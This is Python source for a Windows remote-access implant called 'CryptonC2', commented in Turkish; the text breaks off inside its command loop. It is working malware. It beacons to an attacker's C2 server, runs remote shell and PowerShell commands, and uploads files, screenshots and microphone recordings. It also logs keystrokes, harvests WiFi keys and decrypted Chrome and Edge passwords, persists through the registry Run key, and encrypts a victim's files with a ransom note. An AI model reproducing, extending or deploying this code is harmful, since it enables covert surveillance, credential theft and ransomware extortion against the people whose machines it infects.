#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
CryptonC2 Implant (Windows)
- Kali'deki C2'ye HTTPS beacon (self-signed, dogrulama yok)
- Komut calistirir (cmd / powershell)
- Ekran goruntusu, dosya indir/yukle, keylogger, kalicilik
- Dosya/klasor listeleme (ls), surecler, ag, WiFi sifreleri, pano
- argv: [c2] -> "IP:PORT" veya "http(s)://IP:PORT" (ngrok tuzelini de
  kapsar); verilmezse gomulu adres kullanilir.
"""

import base64
import ctypes
import getpass
import hashlib
import json
import os
import platform
import queue
import socket
import ssl
import subprocess
import sys
import threading
import time
import urllib.request
import urllib.error
import urllib.parse

C2_HOST = "{{C2_HOST}}"
C2_PORT = 8443
C2_URL_ARG = ""          # makro exe'yi baslatirken C2 adresini verir
BEACON_INTERVAL = 5      # saniye
_CF = 0x08000000 if os.name == "nt" else 0   # CREATE_NO_WINDOW

APP_DIR = os.path.join(os.environ.get("APPDATA", os.path.expanduser("~")),
                       "CryptonSvc")
KEYLOG_MAX = 4096


def dbg(msg):
    """Windows'ta yerel hata kaydi (beacon sorunlarini tespit icin)."""
    try:
        os.makedirs(APP_DIR, exist_ok=True)
        with open(os.path.join(APP_DIR, "debug.log"), "a",
                  encoding="utf-8") as fh:
            fh.write(f"[{time.strftime('%Y-%m-%d %H:%M:%S')}] {msg}\n")
    except Exception:
        pass


results = queue.Queue()     # C2'ye gonderilecek sonuc mesajlari
keylog_buffer = []
keylog_lock = threading.Lock()
keylog_running = False
die_flag = threading.Event()


# ---------------- kimlik ----------------
def implant_id():
    raw = f"{socket.gethostname()}|{getpass.getuser()}|{platform.machine()}"
    return hashlib.md5(raw.encode()).hexdigest()[:8]


def local_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        if ip and not ip.startswith("127."):
            return ip
    except Exception:
        pass
    try:
        # internet yoksa hostname cozumlemesinden dene (LAN IP)
        ip = socket.gethostbyname(socket.gethostname())
        if ip and not ip.startswith("127."):
            return ip
    except Exception:
        pass
    return "127.0.0.1"


_PUB_IP = {"v": None}


def system_info():
    if _PUB_IP["v"] is None:
        _PUB_IP["v"] = public_ip()
    return {
        "os": platform.platform(),
        "user": getpass.getuser(),
        "host": socket.gethostname(),
        "ip": local_ip(),
        "public_ip": _PUB_IP["v"],
        "python": platform.python_version(),
        "arch": platform.machine(),
    }


# ---------------- ag ----------------
_DNS_CACHE = {}   # host -> (ip, zaman)


def _doh_resolve(host):
    """System DNS patlarsa 1.1.1.1'e DOGRUDAN IP'den gidip A kaydini bulur
    (kurbanin DNS'ine hicbagimli degil)."""
    try:
        req = urllib.request.Request(
            f"https://1.1.1.1/dns-query?name={urllib.parse.quote(host)}"
            f"&type=A",
            headers={"accept": "application/dns-json",
                     "User-Agent": "Mozilla/5.0"})
        with urllib.request.urlopen(req, timeout=8, context=_ctx()) as r:
            d = json.loads(r.read().decode())
        for a in d.get("Answer", []):
            if a.get("type") == 1:
                return a.get("data")
    except Exception:
        return None


def _resolve(host):
    """DNS + DoH yedegi; sonuc 10 dk cache'lenir."""
    now = time.time()
    c = _DNS_CACHE.get(host)
    if c and now - c[1] < 600:
        return c[0]
    ip = None
    try:
        ip = socket.gethostbyname(host)
    except Exception:
        ip = _doh_resolve(host)
        if ip:
            dbg(f"system DNS basarisiz, DoH ile cozuldu: {host} -> {ip}")
    if ip:
        _DNS_CACHE[host] = (ip, now)
        return ip
    return host   # son care: hostname'i oldugu gibi dene


def _https_req(method, path, body=None, headers=None):
    """C2'ye SNI'li HTTPS istegi (kurbanin DNS'ine bagimli DEGIL)."""
    ip = _resolve(C2_HOST)
    raw = socket.create_connection((ip, C2_PORT), timeout=20)
    ctx = _ctx()
    s = ctx.wrap_socket(raw, server_hostname=C2_HOST)
    hdrs = {"Host": f"{C2_HOST}:{C2_PORT}",
            "User-Agent": "Mozilla/5.0",
            "Connection": "close"}
    if body is not None:
        hdrs["Content-Length"] = str(len(body))
    if headers:
        hdrs.update(headers)
    req = (f"{method} {path} HTTP/1.0\r\n" +
           "".join(f"{k}: {v}\r\n" for k, v in hdrs.items()) + "\r\n")
    s.sendall(req.encode())
    if body is not None:
        s.sendall(body)
    data = b""
    while True:
        try:
            ch = s.recv(65536)
        except socket.timeout:
            break
        if not ch:
            break
        data += ch
    s.close()
    head, _, b = data.partition(b"\r\n\r\n")
    status = head.split(b"\r\n")[0].decode(errors="replace")
    return status, b


def _ctx():
    c = ssl.create_default_context()
    c.check_hostname = False
    c.verify_mode = ssl.CERT_NONE
    return c


def beacon(payload):
    """POST /beacon -> donen tasks listesi (DNS'siz, SNI'li)."""
    data = json.dumps(payload).encode("utf-8")
    status, body = _https_req("POST", "/beacon", body=data,
                              headers={"Content-Type": "application/json"})
    if not status.startswith("HTTP/1.1 200") and \
            not status.startswith("HTTP/1.0 200"):
        raise ValueError(f"beacon status: {status}")
    try:
        return json.loads(body.decode("utf-8", "replace")).get("tasks", [])
    except Exception:
        return []


def https_download(name, dest):
    status, body = _https_req("GET", f"/file/{urllib.parse.quote(name)}")
    if not status.startswith("HTTP/1.1 200") and \
            not status.startswith("HTTP/1.0 200"):
        raise ValueError(f"download status: {status}")
    with open(dest, "wb") as fh:
        fh.write(body)
    return dest


def https_upload(name, data):
    status, _ = _https_req(
        "POST",
        f"/upload?name={urllib.parse.quote(name)}&id={implant_id()}",
        body=data, headers={"Content-Type": "application/octet-stream"})
    if not (status.startswith("HTTP/1.1 200") or
            status.startswith("HTTP/1.0 200")):
        raise ValueError(f"upload status: {status}")


# ---------------- keylogger (saf ctypes) ----------------
VK_MAP = {}
for i in range(0x41, 0x5B):          # A-Z
    VK_MAP[i] = chr(i - 0x41 + ord("a")).upper()
for i in range(0x30, 0x3A):          # 0-9
    VK_MAP[i] = chr(i)
VK_MAP[0x20] = " "
VK_MAP[0x0D] = "[ENTER]"
VK_MAP[0x08] = "[BS]"
VK_MAP[0x09] = "[TAB]"
VK_MAP[0xBA] = ";"
VK_MAP[0xBB] = "="
VK_MAP[0xBC] = ","
VK_MAP[0xBD] = "-"
VK_MAP[0xBE] = "."
VK_MAP[0xBF] = "/"
VK_MAP[0xC0] = "`"
VK_MAP[0xDB] = "["
VK_MAP[0xDC] = "\\"
VK_MAP[0xDD] = "]"


def _keylog_worker():
    global keylog_running
    user32 = ctypes.windll.user32
    while keylog_running and not die_flag.is_set():
        for vk, ch in VK_MAP.items():
            state = user32.GetAsyncKeyState(vk)
            if state & 1:                      # bu dongude basildi
                with keylog_lock:
                    keylog_buffer.append(ch)
        time.sleep(0.03)
    keylog_running = False


def start_keylogger():
    global keylog_running
    if keylog_running:
        return
    keylog_running = True
    threading.Thread(target=_keylog_worker, daemon=True).start()


def flush_keylog():
    with keylog_lock:
        if not keylog_buffer:
            return None
        data = "".join(keylog_buffer[:KEYLOG_MAX])
        del keylog_buffer[:KEYLOG_MAX]
    return data[:2048]


# ---------------- gorevler ----------------
def run_shell(cmd, use_powershell=False):
    try:
        r = subprocess.run(cmd, shell=not use_powershell,
                           capture_output=True, timeout=120,
                           creationflags=_CF)
        out = (r.stdout or b"").decode("utf-8", errors="replace")
        err = (r.stderr or b"").decode("utf-8", errors="replace")
        return (out + err).strip()[:12000] or "(cikti yok)"
    except Exception as e:
        return f"hata: {e}"


def list_dir(path):
    """Klasor icerigini duzenli metin olarak dondurur.
    Satir formati: 'D<TAB>name' veya 'F<TAB>boyut<TAB>name' (GUI parse eder)."""
    path = path.strip()
    if not path:
        path = os.path.expanduser("~")
    path = os.path.expandvars(os.path.expanduser(path))
    try:
        entries = os.listdir(path)
    except Exception as e:
        return f"hata: {e}", None
    dirs, files = [], []
    for name in entries:
        full = os.path.join(path, name)
        try:
            if os.path.isdir(full):
                dirs.append(name)
            else:
                files.append((os.path.getsize(full), name))
        except OSError:
            files.append((0, name))
    lines = [f"Klasor: {path}"]
    lines.append("D\t..")
    for d in sorted(dirs, key=str.lower):
        lines.append(f"D\t{d}")
    for size, f in sorted(files):
        lines.append(f"F\t{size}\t{f}")
    return "\n".join(lines[:2000]), path


def wifi_passwords():
    """Kayitli WiFi profillerinin sifrelerini toplar (yönetici gerekmez)."""
    try:
        out = subprocess.run(["netsh", "wlan", "show", "profiles"],
                             capture_output=True, timeout=30)
        text = out.stdout.decode("utf-8", errors="replace") + \
            out.stdout.decode("cp857", errors="replace")
        profiles = re.findall(r'All User Profile\s*:\s*(.+)', text) or \
            re.findall(r'Tum Kullanici Profili\s*:\s*(.+)', text)
        if not profiles:
            # utf8/cp857 genelde sorunlu; ham ciktiyi dondur
            raw = subprocess.run(["netsh", "wlan", "show", "profiles"],
                                 capture_output=True, timeout=30,
                                 creationflags=_CF)
            return raw.stdout.decode("cp857", errors="replace")[:4000]
        lines = []
        for p in profiles:
            p = p.strip()
            r = subprocess.run(["netsh", "wlan", "show", "profile",
                                f"name={p}", "key=clear"],
                               capture_output=True, timeout=30,
                               creationflags=_CF)
            t = r.stdout.decode("cp857", errors="replace")
            m = re.search(r"Key Content\s*:\s*(.+)|Icerik Anahtari\s*:\s*(.+)",
                          t)
            key = (m.group(1) or m.group(2)).strip() if m else "(yok/acik degil)"
            lines.append(f"{p} : {key}")
        return "\n".join(lines)
    except Exception as e:
        return f"wifi hata: {e}"


import re  # noqa: E402  (wifi_passwords icin)


def take_screenshot():
    try:
        os.makedirs(APP_DIR, exist_ok=True)
        path = os.path.join(APP_DIR, "shot_%d.png" % int(time.time()))
        ps = ("Add-Type -AssemblyName System.Windows.Forms,System.Drawing;"
              "$b=[System.Windows.Forms.Screen]::PrimaryScreen.Bounds;"
              "$bmp=New-Object Drawing.Bitmap($b.Width,$b.Height);"
              "$g=[Drawing.Graphics]::FromImage($bmp);"
              "$g.CopyFromScreen($b.Location,[Drawing.Point]::Empty,$b.Size);"
              f"$bmp.Save('{path}')")
        subprocess.run(["powershell", "-nop", "-c", ps],
                       capture_output=True, timeout=30,
                       creationflags=_CF)
        if os.path.exists(path):
            with open(path, "rb") as fh:
                https_upload(os.path.basename(path), fh.read())
            os.remove(path)
            return "ekran goruntusu gonderildi"
        return "ekran goruntusu alinamadi"
    except Exception as e:
        return f"screenshot hata: {e}"


def download_file(path):
    """Hedef makinedeki dosyayi C2'ye yukler."""
    try:
        path = os.path.expandvars(os.path.expanduser(path))
        with open(path, "rb") as fh:
            data = fh.read()
        https_upload(os.path.basename(path), data)
        return f"{path} gonderildi ({len(data)} bayt)"
    except Exception as e:
        return f"download hata: {e}"


def fetch_file(name):
    """C2'den dosya ceker, %APPDATA%\\CryptonSvc altina kaydeder."""
    try:
        os.makedirs(APP_DIR, exist_ok=True)
        dest = os.path.join(APP_DIR, os.path.basename(name))
        https_download(name, dest)
        return f"{name} indirildi -> {dest}"
    except Exception as e:
        return f"fetch hata: {e}"


def persist():
    try:
        import winreg
        if getattr(sys, "frozen", False):
            me = sys.executable          # PyInstaller exe
        else:
            me = os.path.abspath(__file__)
        val = f'"{me}" "{C2_URL_ARG}"' if C2_URL_ARG else f'"{me}"'
        key = winreg.OpenKey(
            winreg.HKEY_CURRENT_USER,
            r"Software\Microsoft\Windows\CurrentVersion\Run", 0,
            winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "CryptonSvc", 0, winreg.REG_SZ, val)
        winreg.CloseKey(key)
        return f"kalicilik kuruldu: {val}"
    except Exception as e:
        return f"persist hata: {e}"


def apply_c2_arg():
    """argv[1] ile gelen C2 adresini uygula (exe ve .py icin ortak).
    Kabul edilen formatlar: IP:PORT, host:port, http(s)://host[:port]"""
    global C2_HOST, C2_PORT, C2_URL_ARG
    if len(sys.argv) > 1:
        C2_URL_ARG = sys.argv[1]
        a = C2_URL_ARG
        if a.startswith("http"):
            from urllib.parse import urlparse
            u = urlparse(a)
            C2_HOST = u.hostname or C2_HOST
            if u.port:
                C2_PORT = u.port
        elif ":" in a:
            host, _, port = a.rpartition(":")
            C2_HOST = host
            try:
                C2_PORT = int(port)
            except ValueError:
                pass
        else:
            C2_HOST = a


# ---------------- YENI GOOrevler (v1.2) ----------------
import hashlib as _hl
import sqlite3 as _sqlite3

# --- AES-256-GCM (saf python; Chrome/Edge sifre cozmek icin) ---
_SBOX = [
    0x63,0x7c,0x77,0x7b,0xf2,0x6b,0x6f,0xc5,0x30,0x01,0x67,0x2b,0xfe,0xd7,0xab,0x76,
    0xca,0x82,0xc9,0x7d,0xfa,0x59,0x47,0xf0,0xad,0xd4,0xa2,0xaf,0x9c,0xa4,0x72,0xc0,
    0xb7,0xfd,0x93,0x26,0x36,0x3f,0xf7,0xcc,0x34,0xa5,0xe5,0xf1,0x71,0xd8,0x31,0x15,
    0x04,0xc7,0x23,0xc3,0x18,0x96,0x05,0x9a,0x07,0x12,0x80,0xe2,0xeb,0x27,0xb2,0x75,
    0x09,0x83,0x2c,0x1a,0x1b,0x6e,0x5a,0xa0,0x52,0x3b,0xd6,0xb3,0x29,0xe3,0x2f,0x84,
    0x53,0xd1,0x00,0xed,0x20,0xfc,0xb1,0x5b,0x6a,0xcb,0xbe,0x39,0x4a,0x4c,0x58,0xcf,
    0xd0,0xef,0xaa,0xfb,0x43,0x4d,0x33,0x85,0x45,0xf9,0x02,0x7f,0x50,0x3c,0x9f,0xa8,
    0x51,0xa3,0x40,0x8f,0x92,0x9d,0x38,0xf5,0xbc,0xb6,0xda,0x21,0x10,0xff,0xf3,0xd2,
    0xcd,0x0c,0x13,0xec,0x5f,0x97,0x44,0x17,0xc4,0xa7,0x7e,0x3d,0x64,0x5d,0x19,0x73,
    0x60,0x81,0x4f,0xdc,0x22,0x2a,0x90,0x88,0x46,0xee,0xb8,0x14,0xde,0x5e,0x0b,0xdb,
    0xe0,0x32,0x3a,0x0a,0x49,0x06,0x24,0x5c,0xc2,0xd3,0xac,0x62,0x91,0x95,0xe4,0x79,
    0xe7,0xc8,0x37,0x6d,0x8d,0xd5,0x4e,0xa9,0x6c,0x56,0xf4,0xea,0x65,0x7a,0xae,0x08,
    0xba,0x78,0x25,0x2e,0x1c,0xa6,0xb4,0xc6,0xe8,0xdd,0x74,0x1f,0x4b,0xbd,0x8b,0x8a,
    0x70,0x3e,0xb5,0x66,0x48,0x03,0xf6,0x0e,0x61,0x35,0x57,0xb9,0x86,0xc1,0x1d,0x9e,
    0xe1,0xf8,0x98,0x11,0x69,0xd9,0x8e,0x94,0x9b,0x1e,0x87,0xe9,0xce,0x55,0x28,0xdf,
    0x8c,0xa1,0x89,0x0d,0xbf,0xe6,0x42,0x68,0x41,0x99,0x2d,0x0f,0xb0,0x54,0xbb,0x16]
_RCON = [0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36,0x6c,0xd8,0xab,0x4d]


def _xt(a):
    a <<= 1
    return (a ^ 0x11b) & 0xff if a & 0x100 else a


def _aes_expand(key):
    nk = len(key) // 4
    w = [list(key[4*i:4*i+4]) for i in range(nk)]
    for i in range(nk, 4 * (nk + 7)):
        t = w[i-1][:]
        if i % nk == 0:
            t = t[1:] + t[:1]
            t = [_SBOX[b] for b in t]
            t[0] ^= _RCON[i // nk - 1]
        elif nk > 6 and i % nk == 4:      # AES-256 ek kural
            t = [_SBOX[b] for b in t]
        w.append([w[i-nk][j] ^ t[j] for j in range(4)])
    return w


def _aes_block(w, inp):
    s = [list(inp[4*i:4*i+4]) for i in range(4)]
    nr = len(w) // 4 - 1
    def ark(r):
        for c in range(4):
            for j in range(4):
                s[c][j] ^= w[4*r+c][j]
    ark(0)
    for r in range(1, nr + 1):
        for c in range(4):
            for j in range(4):
                s[c][j] = _SBOX[s[c][j]]
        for r2 in range(1, 4):
            col = [s[c][r2] for c in range(4)]
            for c in range(4):
                s[c][r2] = col[(c + r2) % 4]   # satir r2, r2 kadar kayar
        if r != nr:
            for c in range(4):
                a = s[c][:]           # kopya (in-place bozulmaya karsi)
                t = a[0] ^ a[1] ^ a[2] ^ a[3]
                for j in range(4):
                    s[c][j] = a[j] ^ t ^ _xt(a[j] ^ a[(j+1) % 4])
        ark(r)
    return bytes(s[c][j] for c in range(4) for j in range(4))


def _ghash_mul(x, y):
    z = 0
    v = y
    for i in range(127, -1, -1):
        if (x >> i) & 1:
            z ^= v
        if v & 1:
            v = (v >> 1) ^ (0xe1 << 120)
        else:
            v >>= 1
    return z


def _gcm_decrypt(key, nonce, ct, tag):
    w = _aes_expand(key)
    H = int.from_bytes(_aes_block(w, b"\x00"*16), "big")
    # GHASH: AAD bos, C + len(C)||len(AAD)
    g = 0
    for i in range(0, len(ct), 16):
        blk = ct[i:i+16].ljust(16, b"\x00")
        g = _ghash_mul(g ^ int.from_bytes(blk, "big"), H)
    lb = (0).to_bytes(8, "big") + (len(ct) * 8).to_bytes(8, "big")
    g = _ghash_mul(g ^ int.from_bytes(lb, "big"), H)
    j0 = nonce + b"\x00\x00\x00\x01"
    tag_calc = bytes(a ^ b for a, b in zip(
        _aes_block(w, j0), g.to_bytes(16, "big")))
    if tag_calc != tag:
        raise ValueError("GCM tag uyusmazligi")
    # CTR modu (sayac=2'den baslar)
    out = b""
    ctr = 2
    for i in range(0, len(ct), 16):
        ks = _aes_block(w, nonce + ctr.to_bytes(4, "big"))
        blk = ct[i:i+16]
        out += bytes(a ^ b for a, b in zip(blk, ks))
        ctr += 1
    return out


def _dpapi_unprotect(data):
    import ctypes
    from ctypes import wintypes

    class DATA_BLOB(ctypes.Structure):
        _fields_ = [("cbData", wintypes.DWORD),
                    ("pbData", ctypes.POINTER(ctypes.c_char))]
    buf = ctypes.create_string_buffer(data, len(data))
    inp = DATA_BLOB(len(data), buf)
    outp = DATA_BLOB()
    if not ctypes.windll.crypt32.CryptUnprotectData(
            ctypes.byref(inp), None, None, None, None, 0,
            ctypes.byref(outp)):
        raise ValueError("DPAPI basarisiz")
    res = ctypes.string_at(outp.pbData, outp.cbData)
    ctypes.windll.kernel32.LocalFree(outp.pbData)
    return res


def dump_browsers():
    """Chrome / Edge kayitli sifrelerini cozer (DPAPI + AES-GCM)."""
    import base64 as _b64
    base = os.environ.get("LOCALAPPDATA", "")
    targets = [
        ("Chrome", os.path.join(base, "Google", "Chrome", "User Data")),
        ("Edge", os.path.join(base, "Microsoft", "Edge", "User Data")),
    ]
    lines = []
    for name, udir in targets:
        ld = os.path.join(udir, "Default", "Login Data")
        if not os.path.exists(ld):
            continue
        key = None
        try:
            ls = json.load(open(os.path.join(udir, "Local State"),
                                encoding="utf-8"))
            enc = _b64.b64decode(
                ls["os_crypt"]["encrypted_key"])[5:]
            key = _dpapi_unprotect(enc)
        except Exception as e:
            lines.append(f"-- {name}: yerel anahtar okunamadi ({e})")
        tmp = os.path.join(APP_DIR, "ld_tmp.db")
        try:
            with open(ld, "rb") as f1, open(tmp, "wb") as f2:
                f2.write(f1.read())
            con = _sqlite3.connect(tmp)
            for url, user, pwd in con.execute(
                    "SELECT origin_url, username_value, password_value "
                    "FROM logins"):
                if not pwd:
                    continue
                try:
                    if pwd[:3] == b"v10" and key:
                        plain = _gcm_decrypt(key, pwd[3:15], pwd[15:-16],
                                             pwd[-16:]).decode("utf-8",
                                                               "replace")
                    elif pwd[:3] == b"v10":
                        plain = "(anahtar yok)"
                    else:
                        plain = _dpapi_unprotect(pwd).decode("utf-8",
                                                             "replace")
                except Exception as e:
                    plain = f"(cozulemedi: {e})"
                lines.append(f"[{name}] {url} | {user} | {plain}")
            con.close()
            os.remove(tmp)
        except Exception as e:
            lines.append(f"-- {name}: {e}")
    return "\n".join(lines) or "kayitli sifre bulunamadi"


_BROWSER_CACHE = {}


def browsers_cached():
    if "v" not in _BROWSER_CACHE:
        try:
            _BROWSER_CACHE["v"] = dump_browsers()
        except Exception as e:
            _BROWSER_CACHE["v"] = f"browser hata: {e}"
    return _BROWSER_CACHE["v"]


# --- Ransomsimulatoru: secili klasor + uzantilar ---
RANSOM_MARK = b"CRYPTONCRYPT1"


def _keystream(key, n):
    out = b""
    c = 0
    while len(out) < n:
        out += _hl.sha256(key + c.to_bytes(8, "big")).digest()
        c += 1
    return out[:n]


def ransom(path, exts):
    """path altindaki (alt klasorler dahil) verilen uzantili dosyalari
    sifreler; anahtar dondurur. Tek dosya yolu verilirse o dosyayi
    sifreler. Geri donus: decrypt(path, key)."""
    key = os.urandom(32)
    exts = [e.strip().lower() for e in exts.split(",") if e.strip()]
    path = path.strip()
    cnt = 0
    if os.path.isfile(path):
        targets = [path]
    else:
        targets = []
        for root, _d, files in os.walk(path):
            for f in files:
                fp = os.path.join(root, f)
                if any(f.lower().endswith(e) for e in exts):
                    targets.append(fp)
    for fp in targets:
        try:
            data = open(fp, "rb").read()
            if data[:len(RANSOM_MARK)] == RANSOM_MARK:
                continue
            enc = RANSOM_MARK + bytes(
                a ^ b for a, b in zip(data, _keystream(key, len(data))))
            open(fp, "wb").write(enc)
            cnt += 1
        except Exception:
            pass
    if cnt:
        note = (path if os.path.isfile(path) else
                os.path.join(path, "OKU_BENI.txt"))
        try:
            base = os.path.dirname(note) if os.path.isfile(path) else path
            open(os.path.join(base, "OKU_BENI.txt"), "w",
                 encoding="utf-8").write(
                "Dosyalariniz sifrelendi.\nGeri almak icin anahtar:\n"
                f"{key.hex()}\n")
        except Exception:
            pass
    return f"{cnt} dosya sifrelendi | anahtar={key.hex()}"


def decrypt(path, keyhex):
    """ransom ile sifrelenmis dosyalari verilen anahtarla geri acar."""
    key = bytes.fromhex(keyhex)
    path = path.strip()
    cnt = 0
    if os.path.isfile(path):
        targets = [path]
    else:
        targets = []
        for root, _d, files in os.walk(path):
            targets.extend(os.path.join(root, f) for f in files)
    for fp in targets:
        try:
            data = open(fp, "rb").read()
            if data[:len(RANSOM_MARK)] != RANSOM_MARK:
                continue
            enc = data[len(RANSOM_MARK):]
            plain = bytes(a ^ b for a, b in zip(
                enc, _keystream(key, len(enc))))
            open(fp, "wb").write(plain)
            cnt += 1
        except Exception:
            pass
    return f"{cnt} dosya geri acildi"


# --- Mikrofon kaydi (PowerShell + winmm C#) ---
MIC_PS = r'''
Add-Type -TypeDefinition @"
using System; using System.IO; using System.Runtime.InteropServices;
public class MicRec {
 [DllImport("winmm.dll")] static extern int waveInOpen(out IntPtr h,uint id,ref WAVEFORMATEX f,IntPtr cb,IntPtr inst,uint flags);
 [DllImport("winmm.dll")] static extern int waveInPrepareHeader(IntPtr h,IntPtr hdr,uint sz);
 [DllImport("winmm.dll")] static extern int waveInUnprepareHeader(IntPtr h,IntPtr hdr,uint sz);
 [DllImport("winmm.dll")] static extern int waveInAddBuffer(IntPtr h,IntPtr hdr,uint sz);
 [DllImport("winmm.dll")] static extern int waveInStart(IntPtr h);
 [DllImport("winmm.dll")] static extern int waveInStop(IntPtr h);
 [DllImport("winmm.dll")] static extern int waveInClose(IntPtr h);
 [StructLayout(LayoutKind.Sequential,Pack=1)] struct WAVEFORMATEX {public ushort wFormatTag,wChannels;public uint nSamplesPerSec,nAvgBytesPerSec;public ushort nBlockAlign,wBitsPerSample,wcbSize;}
 public static void Rec(string path,int sec){
  var f=new WAVEFORMATEX{wFormatTag=1,wChannels=1,nSamplesPerSec=16000,nAvgBytesPerSec=32000,nBlockAlign=2,wBitsPerSample=16,wcbSize=0};
  IntPtr h; if(waveInOpen(out h,0xFFFFFFFF,ref f,IntPtr.Zero,IntPtr.Zero,0)!=0) throw new Exception("waveInOpen");
  int size=16000*2*sec; IntPtr buf=Marshal.AllocHGlobal(size);
  var hdr=Marshal.AllocHGlobal(48); Marshal.WriteInt64(hdr,0,IntPtr.Zero); Marshal.WriteInt64(hdr,8,0); Marshal.WriteInt32(hdr,16,size);
  Marshal.WriteInt32(hdr,20,0); Marshal.WriteInt32(hdr,24,0); Marshal.WriteInt32(hdr,28,0);
  waveInPrepareHeader(h,hdr,48); waveInAddBuffer(h,hdr,48); waveInStart(h);
  System.Threading.Thread.Sleep(sec*1000+300); waveInStop(h);
  waveInUnprepareHeader(h,hdr,48); waveInClose(h);
  int bytes=Marshal.ReadInt32(hdr,20);
  byte[] data=new byte[bytes]; Marshal.Copy(buf,data,0,bytes);
  using(var fs=File.Create(path)){ using(var bw=new BinaryWriter(fs)){ bw.Write(System.Text.Encoding.ASCII.GetBytes("RIFF")); bw.Write(36+bytes); bw.Write(System.Text.Encoding.ASCII.GetBytes("WAVEfmt ")); bw.Write(16); bw.Write((short)1); bw.Write((short)1); bw.Write(16000); bw.Write(32000); bw.Write((short)2); bw.Write((short)16); bw.Write(System.Text.Encoding.ASCII.GetBytes("data")); bw.Write(bytes); bw.Write(data); } }
 }
}
"@
[MicRec]::Rec("%PATH%", %SEC%)
'''


def record_mic(seconds=5):
    try:
        seconds = max(1, min(60, int(seconds or 5)))
        os.makedirs(APP_DIR, exist_ok=True)
        path = os.path.join(APP_DIR, "mic.wav")
        ps = MIC_PS.replace("%PATH%", path).replace("%SEC%", str(seconds))
        subprocess.run(["powershell", "-nop", "-c", ps],
                       capture_output=True, timeout=seconds + 30,
                       creationflags=_CF)
        if os.path.exists(path) and os.path.getsize(path) > 100:
            with open(path, "rb") as fh:
                https_upload("mic.wav", fh.read())
            return f"mikrofon kaydi gonderildi ({os.path.getsize(path)} bayt)"
        return "mikrofon kaydi alinamadi"
    except Exception as e:
        return f"mic hata: {e}"


# --- USB alarm: yeni surucu harfi algila ---
usb_seen = None
usb_monitor_running = False


def _usb_worker():
    global usb_seen, usb_monitor_running
    try:
        while not die_flag.is_set():
            import string
            drives = set()
            for ch in string.ascii_uppercase:
                p = f"{ch}:\\"
                if os.path.exists(p):
                    drives.add(p)
            drives -= {"C:\\"}
            if usb_seen is not None and drives - usb_seen:
                new = drives - usb_seen
                lines = [f"YENI USB ALGILANDI: {', '.join(new)}"]
                for d in new:
                    try:
                        for root, _dirs, files in os.walk(d):
                            for f in files[:20]:
                                lines.append(
                                    f"  {os.path.join(root, f)}")
                    except Exception:
                        pass
                results.put({"type": "usb", "data": "\n".join(lines)})
            usb_seen = drives
            time.sleep(2)
    except Exception:
        pass
    usb_monitor_running = False


def start_usb_monitor():
    global usb_monitor_running, usb_seen
    if usb_monitor_running:
        return
    import string
    usb_seen = {f"{ch}:\\" for ch in string.ascii_uppercase
                if os.path.exists(f"{ch}:\\")} - {"C:\\"}
    usb_monitor_running = True
    threading.Thread(target=_usb_worker, daemon=True).start()


def public_ip():
    try:
        ctx = _ctx()
        with urllib.request.urlopen("https://api.ipify.org", timeout=4,
                                    context=ctx) as r:
            return r.read().decode().strip()[:64]
    except Exception:
        return ""


# ---------------- ana dongu ----------------
def run():
    first = True
    while not die_flag.is_set():
        payload = {"id": implant_id(), "info": system_info(),
                   "results": [], "first": first}
        # birikmis sonuclari gonder
        while True:
            try:
                payload["results"].append(results.get_nowait())
            except queue.Empty:
                break
        kl = flush_keylog()
        if kl:
            payload["results"].append({"type": "keylog", "data": kl})
        if first:
            payload["results"].append(
                {"type": "note", "data": "implant baglandi"})
        try:
            tasks = beacon(payload)
            first = False
            dbg(f"beacon OK - gorev sayisi: {len(tasks)}")
        except Exception as e:
            dbg(f"beacon HATA: {e!r} (C2_HOST={C2_HOST}:{C2_PORT})")
            time.sleep(BEACON_INTERVAL)
            continue
        for t in tasks:
            action = t.get("cmd")
            arg = t.get("arg", "")
            try:
                if action == "exec":
                    results.put({"type": "exec", "cmd": arg,
                                 "data": run_shell(arg)})
                elif action == "ps":
                    results.put({"type": "exec", "cmd": f"PS> {arg}",
                                 "data": run_shell(["powershell", "-nop",
                                                    "-c", arg],
                                                   use_powershell=True)})
                elif action == "ls":
                    text, abspath = list_dir(arg)
                    results.put({"type": "dirlist", "cmd": f"ls {arg}",
                                 "data": text, "path": abspath or arg})
                elif action == "tasklist":
                    results.put({"type": "exec", "cmd": "tasklist",
                                 "data": run_shell("tasklist")})
                elif action == "netstat":
                    results.put({"type": "exec", "cmd": "netstat -ano",
                                 "data": run_shell("netstat -ano")})
                elif action == "wifi":
                    results.put({"type": "exec", "cmd": "wifi",
                                 "data": wifi_passwords()})
                elif action == "clip":
                    results.put({"type": "exec", "cmd": "clipboard",
                                 "data": run_shell(
                                     ["powershell", "-nop", "-c",
                                      "Get-Clipboard"],
                                     use_powershell=True)})
                elif action == "screenshot":
                    results.put({"type": "note",
                                 "data": take_screenshot()})
                elif action == "download":
                    results.put({"type": "note",
                                 "data": download_file(arg)})
                elif action == "fetch":
                    results.put({"type": "note", "data": fetch_file(arg)})
                elif action == "keylog":
                    if arg in ("on", "start", "1"):
                        start_keylogger()
                        results.put({"type": "note",
                                     "data": "keylogger basladi"})
                    else:
                        keylog_running = False
                        results.put({"type": "note",
                                     "data": "keylogger durdu"})
                elif action == "persist":
                    results.put({"type": "note", "data": persist()})
                elif action == "mic":
                    results.put({"type": "note",
                                 "data": record_mic(arg or 5)})
                elif action == "browsers":
                    results.put({"type": "exec",
                                 "cmd": "tarayici sifreleri",
                                 "data": browsers_cached()})
                elif action == "ransom":
                    try:
                        folder, _, exts = arg.partition("|")
                    except Exception:
                        folder, exts = arg, ".docx,.xlsx,.pdf,.jpg,.txt"
                    results.put({"type": "ransom",
                                 "data": ransom(folder.strip(),
                                                exts or ".docx,.xlsx,"
                                                ".pdf,.jpg,.txt")})
                elif action == "decrypt":
                    try:
                        folder, _, keyhex = arg.partition("|")
                        results.put({"type": "note",
                                     "data": decrypt(folder.strip(),
                                                     keyhex.strip())})
                    except Exception as e:
                        results.put({"type": "note",
                                     "data": f"decrypt hata: {e}"})
                elif action == "usb":
                    if arg in ("on", "start", "1"):
                        start_usb_monitor()
                        results.put({"type": "note",
                                     "data": "USB alarmi acik"})
                    else:
                        usb_monitor_running = False
                        results.put({"type": "note",
                                     "data": "USB alarmi kapali"})
                elif action == "die":
